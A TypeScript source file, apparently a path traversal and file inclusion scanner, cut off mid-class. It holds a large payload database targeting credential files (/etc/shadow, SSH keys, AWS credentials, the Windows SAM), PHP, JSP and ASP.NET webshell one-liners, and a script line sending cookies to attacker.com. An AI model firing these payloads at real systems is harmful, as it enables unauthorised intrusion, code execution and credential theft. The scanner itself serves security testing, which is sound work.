/**
 * Path Traversal / LFI / RFI Vulnerability Scanner - Production Ready
 * 
 * A comprehensive security scanner for detecting:
 * - Local File Inclusion (LFI)
 * - Remote File Inclusion (RFI)
 * - Path Traversal vulnerabilities
 * 
 * REAL TESTING CAPABILITIES:
 * - Sends actual HTTP requests to target URLs
 * - Analyzes response bodies for file content patterns
 * - Detects base64 encoded file contents
 * - Supports both GET and POST injection methods
 * - Multi-platform detection (Unix/Windows)
 * - Encoding bypass testing
 * - Time-based blind detection
 * 
 * @version 2.0.0 Production Ready
 */

import { serve } from "bun";

// ============================================================================
// Types & Interfaces
// ============================================================================

/**
 * Payload category classification
 */
export enum PayloadCategory {
  BASIC_TRAVERSAL = 'basic_traversal',
  URL_ENCODED = 'url_encoded',
  DOUBLE_URL_ENCODED = 'double_url_encoded',
  NULL_BYTE = 'null_byte',
  UTF8_OVERLONG = 'utf8_overlong',
  WINDOWS_SPECIFIC = 'windows_specific',
  LFI_TO_RCE = 'lfi_to_rce',
  PHP_WRAPPERS = 'php_wrappers',
  COMMON_TARGETS = 'common_targets',
  LOG_POISONING = 'log_poisoning',
  ENCODING_BYPASS = 'encoding_bypass',
  FILTER_EVASION = 'filter_evasion'
}

/**
 * Target operating system type
 */
export enum TargetOS {
  UNIX = 'unix',
  WINDOWS = 'windows',
  UNKNOWN = 'unknown'
}

/**
 * Vulnerability severity levels
 */
export enum Severity {
  CRITICAL = 'critical',
  HIGH = 'high',
  MEDIUM = 'medium',
  LOW = 'low',
  INFO = 'info'
}

/**
 * Scan result for a single payload test
 */
export interface PayloadResult {
  payload: string;
  category: PayloadCategory;
  vulnerable: boolean;
  confidence: number; // 0.0 to 1.0
  evidence?: string;
  responseCode?: number;
  responseSize?: number;
  responseTime?: number;
  matchedPattern?: string;
  detectedFile?: string;
  responseBodySnippet?: string;
  testedUrl?: string;
}

/**
 * Complete scan results
 */
export interface ScanResult {
  target: string;
  timestamp: string;
  totalPayloadsTested: number;
  vulnerabilitiesFound: number;
  results: PayloadResult[];
  summary: ScanSummary;
  targetOS: TargetOS;
  baselineResponse?: BaselineInfo;
}

/**
 * Baseline response information
 */
export interface BaselineInfo {
  statusCode: number;
  bodyLength: number;
  responseTime: number;
  bodySnippet: string;
}

/**
 * Scan summary statistics
 */
export interface ScanSummary {
  byCategory: Record<string, { tested: number; found: number }>;
  bySeverity: Record<Severity, number>;
  topVulnerabilities: PayloadResult[];
  scanDuration: number;
  vulnerabilities: Vulnerability[];
}

/**
 * Scanner configuration options
 */
export interface ScannerConfig {
  targetUrl: string;
  parameter?: string;
  method?: 'GET' | 'POST';
  headers?: Record<string, string>;
  body?: string;
  timeout?: number;
  concurrency?: number;
  maxDepth?: number;
  targetOS?: TargetOS;
  includeCategories?: PayloadCategory[];
  excludeCategories?: PayloadCategory[];
  enableTimeBasedDetection?: boolean;
  timeBasedThreshold?: number;
  followRedirects?: boolean;
  customPatterns?: string[];
  maxPayloadsPerCategory?: number;
  verboseLogging?: boolean;
}

/**
 * Detected vulnerability information
 */
export interface Vulnerability {
  id: string;
  type: string;
  severity: Severity;
  title: string;
  description: string;
  payload: string;
  evidence: string;
  confidence: number;
  remediation: string;
  cveReferences: string[];
  owaspCategory: string;
}

// ============================================================================
// Real Payload Database (Production Payloads)
// ============================================================================

/**
 * Production-ready payload database with real attack vectors
 */
class PayloadDatabase {
  private payloads: Map<PayloadCategory, string[]> = new Map();

  constructor() {
    this.initializePayloads();
  }

  private initializePayloads(): void {
    this.initBasicTraversals();
    this.initUrlEncoded();
    this.initDoubleUrlEncoded();
    this.initNullByte();
    this.initUtf8Overlong();
    this.initWindowsSpecific();
    this.initLfiToRce();
    this.initPhpWrappers();
    this.initCommonTargets();
    this.initLogPoisoning();
    this.initEncodingBypass();
    this.initFilterEvasion();
  }

  /**
   * Basic traversal sequences - Most common attack vectors
   */
  private initBasicTraversals(): void {
    this.payloads.set(PayloadCategory.BASIC_TRAVERSAL, [
      // Standard Unix traversals
      '../',
      '..\\',
      '../../',
      '../../../',
      '../../../../',
      '../../../../../../',
      '../../../../../../../../../../',
      // Windows style
      '..\\..\\',
      '..\\..\\..\\',
      '..\\..\\..\\..\\',
      // Mixed separators
      '..\\/..\\/',
      '..//..\\',
      '..\\//..',
      // Double slash tricks
      '..//',
      '..\\\\',
      '....//',
      // Path normalization bypass
      '//..//',
      '///..///',
      '/./..//',
      '/.././../',
      // Current directory tricks
      '././../',
      './/..//',
      './/..//..//',
    ]);
  }

  /**
   * URL-encoded payloads for filter bypass
   */
  private initUrlEncoded(): void {
    this.payloads.set(PayloadCategory.URL_ENCODED, [
      // Basic encoded
      '%2e%2e%2f',
      '%2e%2e/',
      '..%2f',
      '%2e%2e%5c',
      '%2e%2e\\',
      '..%5c',
      // Full path encoded
      '%2e%2e%2f%2e%2e%2f',
      '%2e%2e%2f%2e%2e%2f%2e%2e%2f',
      '%2e%2e%5c%2e%2e%5c',
      '%2e%2e%5c%2e%2e%5c%2e%2e%5c',
      // Slash-only encoding
      '..%2f..%2f..%2f',
      '..%5c..%5c..%5c',
      // Case variation
      '%2E%2E%2F',
      '%2E%2E%5C',
      // Partial encoding
      '.%2e/',
      '.%2e%2f',
      '%2e./%2e%2f',
    ]);
  }

  /**
   * Double URL-encoded payloads for double-decode bypass
   */
  private initDoubleUrlEncoded(): void {
    this.payloads.set(PayloadCategory.DOUBLE_URL_ENCODED, [
      // Full double encoding
      '%252e%252e%252f',
      '%252e%252e%255c',
      '%252e%252e%252f%252e%252e%252f',
      '%252e%252e%255c%252e%252e%255c',
      // Triple encoding attempts
      '%25252e%25252e%25252f',
      // Overlong UTF-8 style
      '%c0%ae%c0%ae%c0%af',
      '%c0%ae%c0%ae/',
      '%c0%ae%c0%ae%5c',
      // Unicode encoding
      '%u002e%u002e%u002f',
      '%u002e%u002e%u005c',
      // Additional bypass techniques
      '%252e%252e%252f%252e%252e%252f%252e%252e%252f',
      '%252e%252e%255c%252e%252e%255c%252e%252e%255c',
    ]);
  }

  /**
   * Null byte injection payloads
   */
  private initNullByte(): void {
    this.payloads.set(PayloadCategory.NULL_BYTE, [
      // Basic null bytes
      '%00',
      '%00../',
      '../%00',
      '..%00/',
      // Null byte with path and extension
      '../../../etc/passwd%00',
      '../../../etc/passwd%00.jpg',
      '../../../etc/passwd%00.php',
      '../../../etc/passwd%00.html',
      '../../../etc/passwd%00.png',
      '../../../etc/passwd%00.txt',
      // Windows null byte
      '..\\..\\..\\windows\\system32\\config\\sam%00.jpg',
      '..\\..\\..\\winnt\\win.ini%00.html',
      // Null in middle of path
      '/etc/pass%00wd',
      '/etc/%00passwd',
      // Combined with other techniques
      '%2e%2e%2f%00',
      '%2e%2e%5c%00',
      '%2500',
      '%2500../',
    ]);
  }

  /**
   * UTF-8 overlong encoding payloads
   */
  private initUtf8Overlong(): void {
    this.payloads.set(PayloadCategory.UTF8_OVERLONG, [
      // Overlong UTF-8 for ..
      '%c0%ae', // .
      '%c0%ae%c0%ae', // ..
      '%c0%ae%c0%ae%c0%af', // ../
      '%c0%ae%c0%ae/', // ../
      '%c0%ae%c0%ae%5c', // ..\
      // Alternative overlong encodings
      '%e0%80%ae', // . (3-byte)
      '%e0%80%ae%e0%80%ae', // .. (3-byte)
      '%e0%80%ae%e0%80%ae%e0%80%af', // ../ (3-byte)
      // 2-byte overlong for /
      '%c0%af', // /
      '%c0%ac', // \
      '%e0%80%af', // / (3-byte)
      '%e0%80%ac', // \ (3-byte)
      // Full paths with overlong
      '%c0%ae%c0%ae%c0%afetc/passwd',
      // 4-byte overlong
      '%f0%80%80%ae%f0%80%80%ae%f0%80%80%af',
      // Fullwidth characters
      '%uff2e%uff2e%uff2f',
      '%uff2e%uff2e%uff5c',
    ]);
  }

  /**
   * Windows-specific path traversal payloads
   */
  private initWindowsSpecific(): void {
    this.payloads.set(PayloadCategory.WINDOWS_SPECIFIC, [
      // Windows directory traversal
      '..\\..\\..\\..\\windows\\system32\\config\\sam',
      '..\\..\\..\\..\\winnt\\win.ini',
      '..\\..\\..\\..\\boot.ini',
      '..\\..\\..\\..\\windows\\repair\\sam',
      '..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
      '..\\..\\..\\..\\windows\\system32\\inetsrv\\MetaBase.xml',
      // UNC paths
      '\\\\localhost\\c$\\windows\\system32\\config\\sam',
      '\\\\127.0.0.1\\c$\\windows\\win.ini',
      '\\\\::1\\c$\\windows\\system32\\config\\SAM',
      // Drive letter absolute paths
      'C:\\windows\\system32\\config\\sam',
      'C:\\windows\\win.ini',
      'C:\\boot.ini',
      'C:\\windows\\system32\\drivers\\etc\\hosts',
      // Forward slash on Windows
      '../../../windows/system32/config/sam',
      '../../../windows/win.ini',
      '../../../boot.ini',
      '../../../windows/system32/drivers/etc/hosts',
      // Environment variable style
      '%SYSTEMROOT%\\win.ini',
      '%SYSTEMROOT%\\System32\\config\\SAM',
      '%WINDIR%\\win.ini',
      // Device paths
      '\\.\\..\\..\\windows\\system32\\config\\sam',
      '\\?\\C:\\windows\\system32\\config\\sam',
      // URL encoded Windows paths
      '..%5c..%5c..%5c..%5cwindows%5csystem32%5cconfig%5csam',
      '..%5c..%5c..%5c..%5cwinnt%5cwin.ini',
    ]);
  }

  /**
   * LFI to RCE payloads - For privilege escalation detection
   */
  private initLfiToRce(): void {
    this.payloads.set(PayloadCategory.LFI_TO_RCE, [
      // /proc/self/environ access
      '/proc/self/environ',
      '../../../proc/self/environ',
      '..%2f..%2f..%2fproc%2fself%2fenviron',
      '%2fproc%2fself%2fenviron',
      // /proc/self/cmdline
      '/proc/self/cmdline',
      '../../../proc/self/cmdline',
      // /proc/self/fd (file descriptors)
      '/proc/self/fd/0',
      '/proc/self/fd/1',
      '/proc/self/fd/2',
      '/proc/self/fd/3',
      '/proc/self/fd/4',
      '/proc/self/fd/5',
      // /proc/version
      '/proc/version',
      '../../../proc/version',
      // Log files that may contain injected code
      '/var/log/apache2/access.log',
      '/var/log/apache2/error.log',
      '/var/log/httpd/access_log',
      '/var/log/httpd/error_log',
      '/var/log/nginx/access.log',
      '/var/log/nginx/error.log',
      '/var/log/auth.log',
      '/var/log/secure',
      '/var/log/messages',
      '/var/log/syslog',
      // Temp files
      '/tmp/sess_',
      '/tmp/phpXXXXXX',
      '/var/tmp/sess_',
      // Session files patterns
      '/var/lib/php/sessions/sess_',
      '/var/lib/php5/sessions/sess_',
      // Writable locations
      '/dev/shm/test',
      '/tmp/lfi_test',
      '/var/tmp/lfi_test',
      // PHP-specific
      '/proc/self/cgroup',
      '/proc/self/mounts',
      '/proc/self/maps',
      '/proc/self/status',
      '/proc/net/tcp',
      '/proc/net/udp',
    ]);
  }

  /**
   * PHP wrapper payloads for advanced exploitation
   */
  private initPhpWrappers(): void {
    this.payloads.set(PayloadCategory.PHP_WRAPPERS, [
      // php://filter (base64 encode)
      'php://filter/read=convert.base64-encode/resource=index.php',
      'php://filter/read=convert.base64-encode/resource=../../../etc/passwd',
      'php://filter/resource=index.php',
      'php://filter/convert.base64-encode/resource=index.php',
      'php://filter/read=string.rot13/resource=index.php',
      'php://filter/read=string.toupper/resource=index.php',
      'php://filter/read=string.tolower/resource=index.php',
      // php://input (POST data injection)
      'php://input',
      'php://input?data=<?php system($_GET["cmd"]); ?>',
      // data:// wrapper
      'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+',
      'data://text/plain,<?php system($_GET["cmd"]); ?>',
      'data://text/plain;base64,PD9waHAgZWNobyBzaGVsbF9leGVjKCRfR0VUW2NtZF0pOyA/Pg==',
      'data:,<?php phpinfo(); ?>',
      // expect:// wrapper
      'expect://id',
      'expect://ls',
      'expect://whoami',
      // phar:// wrapper
      'phar:///path/to/file.phar/test.txt',
      'phar://test.phar/',
      // zip:// wrapper
      'zip:///path/to/file.zip#test.txt',
      'zip://test.zip#test.txt',
      // zlib:// wrapper
      'zlib:/path/to/compressed.file',
      'zlib:data://text/plain,<?php phpinfo(); ?>',
      'compress.zlib://data://text/plain,<?php phpinfo(); ?>',
      // glob:// wrapper
      'glob:///var/www/html/*.php',
      'glob:///etc/*',
      // Multiple filter chains
      'php://filter/read=convert.base64-encode|convert.base64-encode/resource=index.php',
      'php://filter/read=string.rot13|convert.base64-encode/resource=index.php',
      // Iconv filter chains
      'php://filter/read=iconv.UTF-8.UTF-7/resource=index.php',
      'php://filter/read=iconv.US-ASCII.UTF-16/resource=index.php',
      // Compressed wrappers
      'compress.bzip2://data://text/plain,<?php phpinfo(); ?>',
      'compress.bzip2://test.bz2',
    ]);
  }

  /**
   * Common target files for both Unix and Windows
   */
  private initCommonTargets(): void {
    this.payloads.set(PayloadCategory.COMMON_TARGETS, [
      // Linux/Unix system files
      '/etc/passwd',
      '/etc/shadow',
      '/etc/hosts',
      '/etc/resolv.conf',
      '/etc/hostname',
      '/etc/issue',
      '/etc/motd',
      '/etc/fstab',
      '/etc/group',
      // Web root relative targets
      '../../../etc/passwd',
      '../../../etc/shadow',
      '../../../etc/hosts',
      '../../../etc/resolv.conf',
      '../../../../etc/passwd',
      '../../../../etc/shadow',
      '../../../../etc/hosts',
      '../../../../../etc/passwd',
      '../../../../../etc/shadow',
      // Application config files
      '/var/www/html/config.php',
      '/var/www/html/config.yml',
      '/var/www/html/.env',
      '/var/www/html/.htaccess',
      '/var/www/html/wp-config.php',
      '/var/www/html/configuration.php',
      // Database configs
      '/var/www/html/db.php',
      '/var/www/html/database.php',
      // SSH keys
      '/root/.ssh/id_rsa',
      '/root/.ssh/id_dsa',
      '/root/.ssh/authorized_keys',
      // History files
      '/root/.bash_history',
      '/root/.mysql_history',
      // SSL certificates
      '/etc/ssl/private/server.key',
      '/etc/ssl/certs/ca-certificates.crt',
      // AWS credentials
      '/root/.aws/credentials',
      // Docker
      '/var/run/docker.sock',
      // Git
      '/var/www/html/.git/config',
      // Windows specific targets
      '../../../windows/win.ini',
      '../../../windows/system32/drivers/etc/hosts',
      '../../../windows/system32/config/sam',
      '../../../boot.ini',
    ]);
  }

  /**
   * Log poisoning attack vectors
   */
  private initLogPoisoning(): void {
    this.payloads.set(PayloadCategory.LOG_POISONING, [
      // User-Agent injection vectors
      '<?php system($_GET["cmd"]); ?>',
      '<?php eval($_GET["cmd"]); ?>',
      '<?php echo shell_exec($_GET["cmd"]); ?>',
      '<?=`$_GET[cmd]`;?>',
      '<?=$_GET[cmd]();?>',
      '<script>document.location="http://attacker.com/?c="+document.cookie</script>',
      // Referer injection vectors
      '<?php passthru($_GET["cmd"]); ?>',
      '<?php exec($_GET["cmd"]); ?>',
      '<?php popen($_GET["cmd"],"r"); ?>',
      // X-Forwarded-For injection
      '<?php assert($_GET["cmd"]); ?>',
      '<?php preg_replace("/(.*)/e", $_GET["cmd"], ""); ?>',
      // Custom header injection
      '<?php echo exec($_GET["cmd"]); ?>',
      '<?php $f=fopen($_GET[f],"w");fwrite($f,$_GET[c]);fclose($f);?>',
      // Cookie-based injection
      '<?php file_put_contents($_GET[f],$_GET[c]);?>',
      // Base64 encoded payloads
      'PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+',
      // Various function calls
      '<?php system("id"); ?>',
      '<?php echo `id`; ?>',
      '<?php passthru("id"); ?>',
      '<?php shell_exec("id"); ?>',
      '<?php print_r(scandir(".")); ?>',
      '<?php highlight_file(__FILE__); ?>',
      '<?php phpinfo(); ?>',
      // JSP equivalents
      '<%=new java.util.Scanner(Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream()).useDelimiter("\\A").next()%>',
      // ASP.NET equivalents
      '<%@ Page Language="JScript" %><%eval(Request.Item["cmd"],"unsafe");%>',
    ]);
  }

  /**
   * Advanced encoding bypass payloads
   */
  private initEncodingBypass(): void {
    this.payloads.set(PayloadCategory.ENCODING_BYPASS, [
      // HTML entity encoding
      '&#46;&#46;&#47;',
      '&#46;&#46;&#92;',
      '&#056;&#056;&#047;',
      // Hex encoding
      '\x2e\x2e\x2f',
      '\x2e\x2e\x5c',
      // Unicode escapes
      '\u002e\u002e\u002f',
      '\u002e\u002e\u005c',
      // Full-width Unicode
      '\uff2e\uff2e\uff2f',
      '\uff0e\uff0e\uff0f',
      // Tab/newline injection
      '..\t/\t',
      '..\n/\n',
      '..\r/\r',
      // Space injection
      '.. /',
      '.. / .. /',
      // Semicolon separator
      '..;/..;/..;/etc/passwd',
      // Question mark
      '..?/..?/..?/etc/passwd',
      // Plus signs
      '..+/..+/..+/etc/passwd',
      // Pipe character
      '..|/..|/',
      // Quote variations
      "..'/'",
      '..".."',
      '`../`',
      // BOM + path
      '\xef\xbb\xbf../',
    ]);
  }

  /**
   * Filter evasion payloads
   */
  private initFilterEvasion(): void {
    this.payloads.set(PayloadCategory.FILTER_EVASION, [
      // Dot-star-dot pattern (bypasses .. filters)
      '....//',
      '....//....//....//etc/passwd',
      '..././..././..././etc/passwd',
      'foo/../foo/../etc/passwd',
      'public/../public/../etc/passwd',
      'images/../images/../etc/passwd',
      'css/../css/../etc/passwd',
      'js/../js/../etc/passwd',
      // Double URL encoding
      '%252e%252e%252f',
      '%252e%252e%255c',
      // Case manipulation
      '../',
      '..\\',
      // Null byte truncation
      '../etc/passwd%00',
      '../etc/passwd%00.jpg',
      '../etc/passwd%00.php',
      '../etc/passwd%00.html',
      '../etc/passwd%00.png',
      // Absolute path bypass
      '/etc/passwd',
      '/etc/shadow',
      '/etc/hosts',
      // Protocol handlers
      'file:///etc/passwd',
      'file://localhost/etc/passwd',
      'file://127.0.0.1/etc/passwd',
      // PHP-specific bypasses
      'php://filter/convert.base64-encode/resource=/etc/passwd',
      'php://filter/read=convert.base64-encode/resource=./....//....//etc/passwd',
      // Parameter pollution
      'file=/etc/passwd&file=.js',
      'file=shell.jpg&file=/etc/passwd',
      'page=../../../etc/passwd&page=index',
      // Array bypass
      'file[]=../etc/passwd',
      // Semicolon termination
      '../etc/passwd;.js',
      '../etc/passwd;.html',
      // Newline injection
      '../etc/passwd\n.js',
      '../etc/passwd\r\n.html',
      // Tab injection
      '../etc/passwd\t.js',
      // Fragment identifier
      '../etc/passwd#.js',
      '../etc/passwd#.html',
      // Query string trick
      '../etc/passwd?.js',
      '../etc/passwd?x=.html',
      // Extension pre-pending
      '.js/../etc/passwd',
      '.css/../etc/passwd',
      '.html/../etc/passwd',
      // Fake parameter
      '?x=../etc/passwd',
      '#x=../etc/passwd',
      // Double parameters
      'file=upload.jpg&file=../etc/passwd',
      // Very long traversal chain
      '../../../../../../../../../../../../../../../../../../../../etc/passwd',
      '../../../../../../../../../../../../../../../../../../../../../../etc/passwd',
    ]);
  }

  /**
   * Get payloads by category
   */
  getByCategory(category: PayloadCategory): string[] {
    return this.payloads.get(category) || [];
  }

  /**
   * Get all payloads
   */
  getAll(): Map<PayloadCategory, string[]> {
    return this.payloads;
  }

  /**
   * Get total payload count
   */
  getTotalCount(): number {
    let count = 0;
    for (const payloads of this.payloads.values()) {
      count += payloads.length;
    }
    return count;
  }

  /**
   * Get filtered payloads
   */
  getFiltered(
    includeCategories?: PayloadCategory[],
    excludeCategories?: PayloadCategory[],
    maxPerCategory?: number
  ): Map<PayloadCategory, string[]> {
    const result = new Map<PayloadCategory, string[]>();

    for (const [category, payloads] of this.payloads) {
      if (excludeCategories && excludeCategories.includes(category)) continue;
      if (!includeCategories || includeCategories.includes(category)) {
        result.set(category, maxPerCategory ? payloads.slice(0, maxPerCategory) : payloads);
      }
    }

    return result;
  }
}

// ============================================================================
// Production Pattern Matching Engine
// ============================================================================

/**
 * Response pattern matching for detecting successful path traversal
 * Uses real file signatures and content patterns
 */
class PatternMatcher {
  // Unix/Linux file content signatures - REAL PATTERNS
  private readonly unixFileSignatures: Map<string, RegExp> = new Map([
    ['/etc/passwd', /^root:.*:0:0:.*:\/(?:usr\/)?bin\/(?:ba)?sh/m],
    ['/etc/shadow', /root:\$[0-9a-zA-Z\$\.]{20,}:/m],
    ['/etc/hosts', /\s*127\.0\.0\.1\s+localhost/m],
    ['/etc/resolv.conf', /nameserver\s+\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}/m],
    ['/etc/hostname', /^[a-zA-Z0-9][a-zA-Z0-9.-]{0,253}$/m],
    ['/etc/issue', /(Ubuntu|Debian|CentOS|Red Hat|Fedora|Arch Linux)/i],
    ['/proc/version', /Linux version \d+\.\d+\.\d+/m],
    ['/proc/self/environ', /PATH=|HOME=|USER=/m],
    ['/proc/self/cmdline', /(nginx|apache|httpd|php-fpm|python|node|java)/i],
  ]);

  // Windows file content signatures - REAL PATTERNS
  private readonly windowsFileSignatures: Map<string, RegExp> = new Map([
    ['win.ini', /\[fonts\]|\[extensions\]|\[MCI extensions\]|for 16-bit app support/im],
    ['boot.ini', /\[boot loader\]|\[operating systems\]|timeout=\d+/im],
    ['hosts', /\s*localhost\s*/im],
    ['sam', /SAM database file|registry|security account manager/im],
    ['system.ini', /\[drivers\]|\[386Enh\]/im],
  ]);

  // Error patterns indicating potential vulnerability
  private readonly errorPatterns: RegExp[] = [
    /Warning.*include.*failed/i,
    /Warning.*require.*failed/i,
    /Warning.*fopen.*failed/i,
    /Warning.*file_get_contents.*failed/i,
    /Fatal error.*include/i,
    /Fatal error.*require/i,
    /No such file or directory/i,
    /Permission denied/i,
    /Failed opening/i,
    /include_path/i,
    /open_basedir restriction/i,
    /allowed path/i,
    /safe mode/i,
    /URL file-access is disabled/i,
    /failed to open stream/i,
    /stat failed for/i,
    /could not find driver/i,
    /fopen.*Permission denied/i,
    /base64_decode.*invalid characters/i,
    /PHP Warning.*\(\):\s*(Unable to access|Failed opening|No such file)/i,
    /Error reading file/i,
    /File not found/i,
    /Invalid path/i,
    /Path traversal detected/i,
    /Directory listing denied/i,
    /Root document fallthrough/i,
    /Object not found/i,
    /The requested URL was not found/i,
    /Page not found/i,
    /404 Not Found/,
    /Resource interpreted as Script but transferred with MIME type text\/plain/i,
  ];

  /**
   * Check response for real file content signatures
   */
  checkForFileContent(responseBody: string, targetFile: string, osType: TargetOS): {
    matched: boolean;
    evidence: string;
    pattern: string;
    detectedFile: string;
  } {
    const unixPatterns = osType === TargetOS.WINDOWS ? new Map() : this.unixFileSignatures;
    const windowsPatterns = osType === TargetOS.UNIX ? new Map() : this.windowsFileSignatures;

    // Check Unix patterns first
    for (const [fileName, pattern] of unixPatterns) {
      if (targetFile.toLowerCase().includes(fileName.toLowerCase()) || 
          targetFile.includes('etc') || targetFile.includes('proc')) {
        const match = responseBody.match(pattern);
        if (match && match[0]) {
          return {
            matched: true,
            evidence: match[0].substring(0, 300),
            pattern: pattern.source,
            detectedFile: fileName,
          };
        }
      }
    }

    // Check all Unix patterns generically
    for (const [fileName, pattern] of this.unixFileSignatures) {
      const match = responseBody.match(pattern);
      if (match && match[0]) {
        return {
          matched: true,
          evidence: match[0].substring(0, 300),
          pattern: pattern.source,
          detectedFile: fileName,
        };
      }
    }

    // Check Windows patterns
    for (const [fileName, pattern] of windowsPatterns) {
      if (targetFile.toLowerCase().includes(fileName.toLowerCase()) ||
          targetFile.toLowerCase().includes('windows') || targetFile.toLowerCase().includes('win')) {
        const match = responseBody.match(pattern);
        if (match && match[0]) {
          return {
            matched: true,
            evidence: match[0].substring(0, 300),
            pattern: pattern.source,
            detectedFile: fileName,
          };
        }
      }
    }

    // Check all Windows patterns generically
    for (const [fileName, pattern] of this.windowsFileSignatures) {
      const match = responseBody.match(pattern);
      if (match && match[0]) {
        return {
          matched: true,
          evidence: match[0].substring(0, 300),
          pattern: pattern.source,
          detectedFile: fileName,
        };
      }
    }

    return { matched: false, evidence: '', pattern: '', detectedFile: '' };
  }

  /**
   * Check for base64 encoded file content in response
   */
  checkForBase64Content(responseBody: string): { found: boolean; decodedContent?: string } {
    // Look for substantial base64 strings
    const base64Pattern = /[A-Za-z0-9+/]{50,}={0,2}/g;
    const matches = responseBody.match(base64Pattern);

    if (matches) {
      for (const match of matches) {
        try {
          const decoded = Buffer.from(match, 'base64').toString('utf-8');
          
          // Check if decoded content looks like a known file format
          if (/^root:.*:0:0:/m.test(decoded) || 
              /^\[fonts\]/im.test(decoded) ||
              /127\.0\.0\.1\s+localhost/m.test(decoded) ||
              /<\?php/m.test(decoded) ||
              /Linux version \d+/m.test(decoded)) {
            return {
              found: true,
              decodedContent: decoded.substring(0, 500),
            };
          }
        } catch {
          // Ignore decoding errors
        }
      }
    }

    return { found: false };
  }

  /**
   * Check for error messages that might indicate vulnerability
   */
  checkForErrors(responseBody: string): { hasError: boolean; errorMessages: string[] } {
    const errors: string[] = [];

    for (const pattern of this.errorPatterns) {
      const match = responseBody.match(pattern);
      if (match && match[0]) {
        errors.push(match[0]);
      }
    }

    return {
      hasError: errors.length > 0,
      errorMessages: errors.slice(0, 5), // Limit to 5 error messages
    };
  }

  /**
   * Calculate confidence score based on response analysis
   */
  calculateConfidence(
    statusCode: number,
    responseBody: string,
    normalResponseSize: number,
    normalResponseTime: number,
    actualResponseTime: number,
    fileContentMatch: { matched: boolean },
    base64Check: { found: boolean },
    errorCheck: { hasError: boolean }
  ): number {
    let confidence = 0;

    // Status code analysis
    if (statusCode === 200) confidence += 0.25;
    else if (statusCode === 301 || statusCode === 302) confidence += 0.15;
    else if (statusCode === 403) confidence += 0.2; // Access denied might mean file exists
    else if (statusCode === 500) confidence += 0.1; // Server error might indicate processing occurred

    // Size difference from baseline
    const sizeDiff = Math.abs(responseBody.length - normalResponseSize);
    if (sizeDiff > 100 && sizeDiff < 100000) {
      confidence += Math.min(0.2, sizeDiff / 10000);
    }

    // Content analysis - strongest indicator
    if (fileContentMatch.matched) {
      confidence += 0.35;
    }

    // Error-based detection
    if (errorCheck.hasError) {
      confidence += 0.1;
    }

    // Base64 content check
    if (base64Check.found) {
      confidence += 0.25;
    }

    // Time-based analysis (blind LFI)
    const timeDiff = actualResponseTime - normalResponseTime;
    if (timeDiff > 2000) {
      confidence += 0.15;
    }

    return Math.min(1.0, confidence);
  }
}

// ============================================================================
// Production HTTP Client
// ============================================================================

/**
 * HTTP client for making real requests to targets
 */
class HttpClient {
  private defaultHeaders: Record<string, string> = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Accept-Encoding': 'gzip, deflate',
    'Connection': 'keep-alive',
  };

  private timeout: number;
  private maxResponseSize: number;

  constructor(timeout: number = 15000, maxResponseSize: number = 1048576) {
    this.timeout = timeout;
    this.maxResponseSize = maxResponseSize;
  }

  /**
   * Make a real HTTP request
   */
  async request(
    url: string,
    method: string = 'GET',
    headers?: Record<string, string>,
    body?: string | null
  ): Promise<{
    status: number;
    headers: Headers;
    body: string;
    time: number;
    success: boolean;
    error?: string;
  }> {
    const startTime = Date.now();

    try {
      const mergedHeaders = { ...this.defaultHeaders, ...headers };

      const options: RequestInit = {
        method,
        headers: mergedHeaders,
        redirect: 'follow',
        signal: AbortSignal.timeout(this.timeout),
      };

      if (body && method !== 'GET') {
        options.body = body;
      }

      const response = await fetch(url, options);

      let responseBody = '';
      try {
        const contentType = response.headers.get('content-type') || '';
        
        if (contentType.includes('image') || contentType.includes('binary')) {
          responseBody = `[Binary content: ${contentType}, Size: ${response.headers.get('content-length') || 'unknown'} bytes]`;
        } else {
          const buffer = await response.arrayBuffer();
          responseBody = new TextDecoder().decode(buffer).substring(0, this.maxResponseSize);
        }
      } catch {
        responseBody = '[Unable to read response body]';
      }

      const endTime = Date.now();

      return {
        status: response.status,
        headers: response.headers,
        body: responseBody,
        time: endTime - startTime,
        success: true,
      };
    } catch (error) {
      const endTime = Date.now();

      let errorMessage = 'Unknown error';
      if (error instanceof Error) {
        if (error.name === 'AbortError') {
          errorMessage = `Request timed out after ${this.timeout}ms`;
        } else {
          errorMessage = error.message;
        }
      }

      return {
        status: 0,
        headers: new Headers(),
        body: '',
        time: endTime - startTime,
        success: false,
        error: errorMessage,
      };
    }
  }

  /**
   * Make a GET request
   */
  async get(url: string, headers?: Record<string, string>) {
    return this.request(url, 'GET', headers);
  }

  /**
   * Make a POST request
   */
  async post(url: string, headers?: Record<string, string>, body?: string) {
    return this.request(url, 'POST', headers, body);
  }
}

// ============================================================================
// Main Scanner Class - Production Implementation
// ============================================================================

/**
 * Path Traversal / LFI / RFI Vulnerability Scanner - Production Ready
 */
export class PathTraversalScanner {
  private payloadDatabase: PayloadDatabase;
  private patternMatcher: PatternMatcher;
  private httpClient: HttpClient;
  private config: Required<Omit<ScannerConfig, 'includeCategories' | 'excludeCategories'>> & {
    includeCategories: PayloadCategory[];
    excludeCategories: PayloadCategory[];
  };

  constructor(config: ScannerConfig) {
    this.payloadDatabase = new PayloadDatabase();
    this.patternMatcher = new PatternMatcher();
    this.httpClient = new HttpClient(config.timeout || 15000);

    this.config = {
      targetUrl: config.targetUrl,
      parameter: config.parameter || 'file',
      method: config.method || 'GET',
      headers: config.headers || {},
      body: config.body || '',
      timeout: config.timeout || 15000,
      concurrency: config.concurrency || 10,
      maxDepth: config.maxDepth || 10,
      targetOS: config.targetOS || TargetOS.UNKNOWN,
      includeCategories: config.includeCategories || [],
      excludeCategories: config.excludeCategories || [],
      enableTimeBasedDetection: config.enableTimeBasedDetection ?? true,
      timeBasedThreshold: config.timeBasedThreshold || 5000,
      followRedirects: config.followRedirects !== undefined ? config.followRedirects : true,
      customPatterns: config.customPatterns || [],
      maxPayloadsPerCategory: config.maxPayloadsPerCategory || 30,
      verboseLogging: config.verboseLogging ?? false,
    };
  }

  /**
   * Run a full scan against the target with real HTTP requests
   */
